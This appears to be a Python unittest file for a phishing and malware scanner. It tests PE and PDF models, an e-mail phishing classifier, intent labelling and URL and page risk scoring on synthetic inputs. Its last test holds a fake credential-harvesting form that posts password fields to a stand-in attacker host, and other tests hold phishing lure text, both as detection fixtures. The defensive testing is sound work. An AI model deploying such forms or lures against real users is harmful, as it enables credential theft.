"""New model layers: PE / PDF static-feature models, e-mail v2 text model, intent text heads. Synthetic inputs only; nothing is executed."""
import os
import struct
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from hyper.analysis import email_model, files, intent, pdf_ml, pe_ml


def tiny_pe(sections=1, imports=False):
    """smallest PE the parser accepts: DOS header, PE header, optional header (PE32), section table, one section of padding"""
    dos = b"MZ" + b"\0" * 58 + struct.pack("<I", 0x80) + b"\0" * 64
    coff = struct.pack("<HHIIIHH", 0x14c, sections, 1700000000, 0, 0, 224, 0x102)
    opt = bytearray(224)
    struct.pack_into("<H", opt, 0, 0x10B)
    struct.pack_into("<I", opt, 16, 0x1000)             # entry point
    struct.pack_into("<H", opt, 68, 2)                  # GUI
    struct.pack_into("<I", opt, 92, 16)                 # number of rva and sizes
    sec = b""
    off = 0x200
    for i in range(sections):
        sec += struct.pack("<8sIIIIIIHHI", (".text" if i == 0 else ".s%d" % i).encode(), 0x1000, 0x1000 * (i + 1), 0x200, off + 0x200 * i, 0, 0, 0, 0, 0x60000020)
    hdr = dos + b"PE\0\0" + coff + bytes(opt) + sec
    hdr += b"\0" * (off - len(hdr))
    return hdr + b"\x90" * (0x200 * sections)


class PeLayer(unittest.TestCase):
    def test_parser_reads_a_minimal_pe_and_rejects_non_pe(self):
        s = pe_ml.summary_from_bytes(tiny_pe(2))
        self.assertEqual((s["nsec"], s["machine"], s["subsystem"]), (2, 0x14c, 2))
        self.assertEqual(len(s["sections"]), 2)
        self.assertIsNone(pe_ml.summary_from_bytes(b"MZ" + b"\0" * 10))
        self.assertIsNone(pe_ml.summary_from_bytes(b"not a program"))

    def test_truncated_or_corrupt_headers_never_raise(self):
        good = tiny_pe(1)
        for cut in (0x40, 0x84, 0x100, 0x150, 0x1ff):
            pe_ml.summary_from_bytes(good[:cut])           # may be None, must not raise
        bad = bytearray(good); bad[0x3C:0x40] = b"\xff\xff\xff\x7f"
        self.assertIsNone(pe_ml.summary_from_bytes(bytes(bad)))

    def test_prediction_is_a_probability_and_deterministic(self):
        r1, r2 = pe_ml.predict(tiny_pe(3)), pe_ml.predict(tiny_pe(3))
        self.assertEqual(r1, r2)
        self.assertTrue(0 <= r1["p"] <= 1)
        self.assertIsNone(pe_ml.predict(b"hello"))

    def test_file_analysis_records_the_model_and_never_executes(self):
        r = files.analyze(tiny_pe(2), "setup.exe", vt_lookup=False)
        self.assertEqual(r["type"], "pe")
        ml = r["details"].get("ml")
        self.assertIsNotNone(ml)
        self.assertEqual(ml["model"], "pe-v1")
        self.assertIn("test_auc", ml)

    def test_ml_alone_cannot_make_a_file_dangerous(self):
        ev, out = [], {"details": {}}
        files._ml("pe", tiny_pe(2), ev, out)
        self.assertLessEqual(sum(p for *_, p in ev), 25)


class PdfLayer(unittest.TestCase):
    def test_small_pdfs_are_outside_the_training_range(self):
        small = b"%PDF-1.4\n" + b"1 0 obj<<>>endobj\n" * 20 + b"%%EOF"
        self.assertLess(len(small), pdf_ml.MIN_SIZE)
        self.assertIsNone(pdf_ml.predict(small))

    def test_large_pdf_gets_a_probability(self):
        big = b"%PDF-1.7\n" + (b"BT /F1 12 Tf (hello world) Tj ET\n" * 2000) + b"%%EOF"
        r = pdf_ml.predict(big)
        self.assertTrue(0 <= r["p"] <= 1)
        self.assertIsNone(pdf_ml.predict(b"PK" + big))


class EmailV2(unittest.TestCase):
    def test_v2_is_loaded_and_orders_phish_above_business_mail(self):
        self.assertIn("v2", email_model.PATH)
        ph = email_model.score("Dear customer your account has been suspended verify your password immediately or it will be closed within 24 hours click here")
        ok = email_model.score("Hi team attaching the agenda for Thursday planning meeting please review the budget numbers before we meet and tell me if anything is missing")
        self.assertGreater(ph["p"], 0.9)
        self.assertLess(ok["p"], 0.3)

    def test_too_short_text_gives_no_score(self):
        self.assertIsNone(email_model.score("hi"))


class IntentTextHeads(unittest.TestCase):
    def test_only_gated_heads_are_loaded(self):
        heads = intent._text_heads()
        self.assertEqual(set(heads), {"payment_theft", "otp_theft"})          # the credential head failed its external gold gate and stays out

    def test_text_estimate_is_labelled_as_such_and_skipped_when_forms_confirm(self):
        t = "Update your payment method. Enter your credit card number, expiration date and security code to confirm billing information. " * 8
        r = intent.analyze("http://pay-update.example/x", {"evidence": []}, {"status": "ok", "facts": {"title": "Billing", "inputs": 2}, "page_text": t})
        lab = {l["key"]: l for l in r["labels"]}
        self.assertIn("payment_theft", lab)
        self.assertIn("تقدير نصي", lab["payment_theft"]["why"][0])
        r2 = intent.analyze("http://pay-update.example/x", {"evidence": []}, {"status": "ok", "facts": {"title": "Billing", "inputs": 2, "card_fields": 3}, "page_text": t})
        self.assertFalse(any("تقدير نصي" in w for l in r2["labels"] if l["key"] == "payment_theft" for w in l["why"]))


if __name__ == "__main__":
    unittest.main()


class IntentAssessHonesty(unittest.TestCase):
    """A weak trained-head hit (probability just over its threshold) must not be reported as a confirmed goal."""

    def _lab(self, why):
        return {"labels": [{"key": "financial_theft", "name": "x", "why": why}]}

    def test_weak_model_hit_alone_is_insufficient(self):
        from hyper.analysis import intent
        out = intent.assess(self._lab(["النموذج المدرَّب (financial_theft) احتمال 46%", "كلمات مؤثرة: account، bank"]), "Dangerous")
        self.assertEqual(out["assessment"], "insufficient")
        self.assertEqual(out["labels"][0]["confidence"], "low")

    def test_strong_model_hit_is_confirmed_on_dangerous(self):
        from hyper.analysis import intent
        out = intent.assess(self._lab(["النموذج المدرَّب (financial_theft) احتمال 91%", "كلمات مؤثرة: account، bank", "كلمات أو علامات بنكية"]), "Dangerous")
        self.assertEqual(out["assessment"], "confirmed")

    def test_url_scaffolding_terms_are_not_shown(self):
        from hyper.analysis import intent
        self.assertEqual(intent._terms(["www", "https", "https www", "login", "wallet"]), ["login", "wallet"])


_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


class PinnedDatabase(unittest.TestCase):
    """HYPER_DB_* must win over the integration's per-deployment TURSO_* values."""

    def _run(self, env):
        import subprocess
        code = "from hyper import remote_db as r; print(r.PINNED, r.URL, r.TOKEN, r.enabled())"
        e = {k: v for k, v in os.environ.items() if not k.startswith(("TURSO_", "HYPER_DB_"))}
        e.update(env)
        out = subprocess.run([sys.executable, "-I", "-c", "import sys; sys.path.insert(0, %r); %s" % (_ROOT, code)],
                             capture_output=True, text=True, env=e, cwd=_ROOT).stdout.split()
        return out

    def test_pinned_wins(self):
        out = self._run({"TURSO_DATABASE_URL": "libsql://dpl-x.turso.io", "TURSO_AUTH_TOKEN": "t1",
                         "HYPER_DB_URL": "libsql://main.turso.io", "HYPER_DB_TOKEN": "t2"})
        self.assertEqual(out, ["True", "https://main.turso.io", "t2", "True"])

    def test_falls_back_to_integration_values(self):
        out = self._run({"TURSO_DATABASE_URL": "libsql://dpl-x.turso.io", "TURSO_AUTH_TOKEN": "t1"})
        self.assertEqual(out, ["False", "https://dpl-x.turso.io", "t1", "True"])


class SharedPlatformCalibration(unittest.TestCase):
    """A tenant page on vercel.app / github.io must not be called suspicious from the URL model alone."""

    def test_platform_tenant_is_capped_but_brand_phishing_is_not(self):
        os.environ.setdefault("HYPER_NO_DB", "1")
        from hyper.analysis import url_layer
        benign = url_layer.analyze("https://myapp.web.app/")
        self.assertEqual(benign.get("decision"), "unknown")
        self.assertTrue(benign.get("shared_platform"))
        bad = url_layer.analyze("https://paypal-secure-login.vercel.app/")
        self.assertEqual(bad.get("decision"), "phishing")

    def test_junk_terms_and_lone_password_field(self):
        from hyper.analysis import intent
        self.assertEqual(intent._terms(["has_password_field__", "vercel", "vercel app", "wallet"]), ["wallet"])
        out = {"labels": [{"label": "credential_theft", "why": ["حقل كلمة مرور في الصفحة", "النموذج المدرَّب (credential_theft) احتمال 67%"]}]}
        res = intent.assess(out, "Unknown", deceptive=False)
        self.assertEqual(res["assessment"], "insufficient")


class RedirectToLoginNote(unittest.TestCase):
    def test_login_redirect_is_stated(self):
        from unittest import mock
        os.environ.setdefault("HYPER_NO_DB", "1")
        from hyper.analysis import content
        html = "<html><title>Sign in</title><form action='/login' method='post'><input type='password' name='p'></form><p>" + "Welcome back, please sign in to continue to your private workspace. " * 12 + "</p></html>"
        fake = ("https://app.example.org/login?next=/private/1", 200, html,
                ["https://app.example.org/private/1", "https://app.example.org/login?next=/private/1"], "direct", None)
        import sys
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "ml"))
        import pipeline as P
        find, _ = P.make_domain_finder()
        with mock.patch.object(content, "fetch_resilient", return_value=fake), mock.patch.object(content, "is_internal_host", return_value=False):
            r = content.analyze("https://app.example.org/private/1", find)
        self.assertIn("redirected_to_login", [e["type"] for e in r.get("evidence", [])])


class SharedPlatformDangerNeedsHardEvidence(unittest.TestCase):
    PAD = "<p>" + "Lorem ipsum dolor sit amet consectetur adipiscing elit sed do eiusmod. " * 14 + "</p>"

    def _scan(self, url, body):
        from unittest import mock
        os.environ.setdefault("HYPER_NO_DB", "1")
        import sys
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "ml"))
        import pipeline as P
        from hyper.analysis import content, url_layer, assess
        html = f"<html><head><title>x</title></head><body>{body}{self.PAD}</body></html>"
        find, _ = P.make_domain_finder()
        with mock.patch.object(content, "fetch_resilient", return_value=(url, 200, html, [url], "direct", None)), \
                mock.patch.object(content, "is_internal_host", return_value=False):
            c = content.analyze(url, find)
        return assess.assess({"url": url_layer.analyze(url), "content": c})

    def test_brand_clone_project_on_github_pages_is_suspicious_not_dangerous(self):
        r = self._scan("https://someone.github.io/netflixclone/",
                       "<h1>Netflix clone</h1><form action='/signin' method='post'><input name=e><input type=password name=p></form>")
        self.assertEqual(r["level"], "Suspicious")
        self.assertLessEqual(r["score"], 74)

    def test_form_posting_elsewhere_on_platform_stays_dangerous(self):
        r = self._scan("https://someone.github.io/netflixclone/",
                       "<h1>Netflix</h1><form action='https://collect.evil-host.top/p.php' method='post'><input name=e><input type=password name=p></form>")
        self.assertEqual(r["level"], "Dangerous")
